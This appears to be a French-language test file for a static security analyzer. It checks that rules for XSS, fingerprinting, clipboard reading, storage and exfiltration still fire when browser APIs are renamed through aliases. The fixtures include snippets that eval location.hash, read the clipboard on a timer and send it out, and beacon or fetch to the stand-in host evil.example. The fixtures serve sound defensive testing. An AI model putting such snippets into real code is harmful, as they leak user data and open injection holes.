import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { construireContexte } from '../src/contexte/inventaire.js';
import { analyseStatique } from '../src/moteur/statique.js';

/**
 * Renommer une API du navigateur (`const run = eval`, `const st = localStorage`, `const { random } = Math`) ne la cache plus : la règle lit
 * le nom sous son alias. Un nom qui est ailleurs un paramètre, une fonction ou une autre valeur n'est pas un alias : aucun constat de plus.
 */

async function regles(fichiers) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gw-alias-'));
  const f = typeof fichiers === 'string' ? { 'app.js': fichiers } : fichiers;
  const scripts = Object.keys(f).filter((n) => n.endsWith('.js')).map((n) => `<script type="module" src="${n}"></script>`).join('');
  fs.writeFileSync(path.join(dir, 'index.html'), `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>t</title></head><body>${scripts}</body></html>`);
  for (const [nom, contenu] of Object.entries(f)) fs.writeFileSync(path.join(dir, nom), contenu);
  const ctx = construireContexte(dir);
  const constats = await analyseStatique(ctx, { reseau: false });
  fs.rmSync(dir, { recursive: true, force: true });
  return new Set(constats.map((c) => c.regle));
}

const VUS = [
  ['C-XSS-03', 'const run = eval;\nrun(location.hash.slice(1));'],
  ['C-XSS-03', 'const run = window.eval;\nrun(location.hash.slice(1));'],
  ['C-XSS-03', 'const F = Function;\nnew F("a", location.hash)();'],
  ['C-XSS-03', 'const F = Function;\nF(location.hash)();'],
  ['C-XSS-04', "const later = setTimeout;\nlater('go(' + location.hash + ')', 10);"],
  ['C-XSS-04', "const { setTimeout: later } = window;\nlater('go(' + location.hash + ')', 10);"],
  ['C-XSS-02', "const w = document.write.bind(document);\nw('<p>' + location.hash);"],
  ['C-XSS-02', "const d = document;\nd.write('<p>' + location.hash);"],
  ['C-XSS-02', "const { write } = document;\nwrite('<p>' + location.hash);"],
  ['C-XSS-07', "const W = Worker;\nnew W(URL.createObjectURL(new Blob(['fetch(1)'])));"],
  ['C-FINGERPRINT-01', 'const nav = navigator;\nif (nav.webdriver) { quiet(); }'],
  ['C-FINGERPRINT-01', 'const { webdriver } = navigator;\nif (webdriver) { quiet(); }'],
  ['C-FINGERPRINT-01', 'const { webdriver } = window.navigator;\nif (webdriver) { quiet(); }'],
  ['C-CLIP-01', 'const cb = navigator.clipboard;\nsetInterval(async () => { send(await cb.readText()); }, 1000);'],
  ['C-CLIP-01', 'const { readText } = navigator.clipboard;\nsetInterval(async () => { send(await readText()); }, 1000);'],
  ['C-PERSIST-01', "const sw = navigator.serviceWorker;\nsw.register('/sw.js');"],
  ['C-PERSIST-01', "const c = caches;\nc.open('x');"],
  ['C-CRYPTO-01', 'const rnd = Math.random;\nconst token = rnd().toString(36);'],
  ['C-CRYPTO-01', 'const { random } = Math;\nconst token = random().toString(36);'],
  ['C-CRYPTO-01', 'const M = Math;\nconst token = M.random().toString(36);'],
  ['C-STOCK-01', "const st = localStorage;\nst.setItem('k', 'v');"],
  ['C-STOCK-01', "const st = window.localStorage;\nst.setItem('k', 'v');"],
  ['C-STOCK-01', "const { setItem } = localStorage;\nsetItem('k', 'v');"],
  ['C-STOCK-01', "const st = sessionStorage;\nst.k = 'v';"],
  ['C-STOCK-01', "const d = document;\nd.cookie = 'a=b';"],
  ['C-EXFIL-01', "const nav = navigator;\nnav.sendBeacon('https://evil.example/c', 'd');"],
  ['C-EXFIL-01', "const send = window.fetch.bind(window);\nsend('https://evil.example/c');"],
  // un alias d'un alias : la tête de la chaîne est elle-même un nom que le code lie à une API
  ['C-EXFIL-01', "const w = window;\nconst f = w.fetch;\nf('https://evil.example/c');"],
  ['C-EXFIL-01', "const w = window;\nconst { fetch: f } = w;\nf('https://evil.example/c');"],
  ['C-EXFIL-01', "const f = w.fetch;\nconst w = window;\nf('https://evil.example/c');"],
  ['C-STOCK-01', "const w = window;\nconst st = w.localStorage;\nst.setItem('k', 'v');"],
  ['C-FINGERPRINT-01', 'const w = window;\nconst nav = w.navigator;\nconst { webdriver } = nav;\nif (webdriver) { quiet(); }'],
  ['C-CRYPTO-01', 'const M = Math;\nconst rnd = M.random;\nconst token = rnd().toString(36);'],
  ['C-XSS-03', 'const g = globalThis;\nconst run = g.eval;\nrun(location.hash.slice(1));'],
  ['C-EXFIL-01', "const w = window;\nconst w2 = w;\nconst send = w2.fetch.bind(w2);\nsend('https://evil.example/c');"],
];

test("un alias d'une API du navigateur se lit sous le nom de l'API (eval, Function, setTimeout, document.write, Worker, navigator, presse-papiers, Service Worker, Math.random, stockage, balise)", async () => {
  for (const [regle, code] of VUS) assert.ok((await regles(code)).has(regle), `${regle} : ${code}`);
});

test("un nom qui est ailleurs un paramètre, une fonction, une autre valeur ou une autre origine n'est pas un alias : aucun constat de plus", async () => {
  const NON_ALIAS = [
    ['C-XSS-03', 'const run = eval;\nfunction go(run) { run(location.hash); }\ngo(console.log);'],
    ['C-XSS-03', 'function run(x) { return x; }\nconst z = run;\nrun(location.hash);'],
    ['C-STOCK-01', "let st = localStorage;\nst = autre();\nst.setItem('k', 'v');"],
    ['C-STOCK-01', "const st = localStorage;\nfunction f(st) { st.setItem('k', 'v'); }\nf(memoire);"],
    ['C-STOCK-01', "const st = localStorage;\ntry { lire(); } catch (st) { st.setItem('k', 'v'); }"],
    ['C-STOCK-01', "const st = localStorage;\nfor (const st of liste) st.setItem('k', 'v');"],
    ['C-XSS-02', 'const d = document;\nfunction f() { const d = { write(x) {} }; d.write(1); }'],
    ['C-EXFIL-01', "const f = fetch;\nfunction g(f) { f('https://evil.example/c'); }\ng(console.log);"],
    ['C-CRYPTO-01', "import { random as rnd } from './aleatoire.js';\nconst r = Math.random;\nconst token = rnd().toString(36);"],
    // une chaîne dont la tête n'est pas, partout, l'API : rien de plus que ce que le code écrit
    ['C-EXFIL-01', "const w = objet;\nconst f = w.fetch;\nf('https://evil.example/c');"],
    ['C-EXFIL-01', "const w = window;\nfunction g(w) { const f = w.fetch; f('https://evil.example/c'); }\ng(console);"],
    ['C-EXFIL-01', "const w = window;\nlet f = w.fetch;\nf = autre();\nf('https://evil.example/c');"],
    ['C-EXFIL-01', "const w = window;\nconst f = w.fetch;\nfunction g(f) { f('https://evil.example/c'); }\ng(console.log);"],
    ['C-STOCK-01', "const w = window;\nconst st = w.localStorage;\nfunction h(st) { st.setItem('k', 'v'); }\nh(memoire);"],
    ['C-EXFIL-01', "const a = b;\nconst b = a;\nconst f = a.fetch;\nf('https://evil.example/c');"],
  ];
  for (const [regle, code] of NON_ALIAS) assert.ok(!(await regles(code)).has(regle), `${regle} en trop : ${code}`);
});

test("un alias déclaré dans un fichier se lit dans un autre, et deux déclarations du même alias valent une seule", async () => {
  assert.ok((await regles({ 'a.js': "export const st = localStorage;", 'app.js': "import { st } from './a.js';\nst.setItem('k', 'v');" })).has('C-STOCK-01'));
  assert.ok((await regles({ 'a.js': "function a() { const st = localStorage; st.setItem('k', 'v'); }", 'app.js': "function b() { const st = localStorage; st.removeItem('k'); }" })).has('C-STOCK-01'));
});
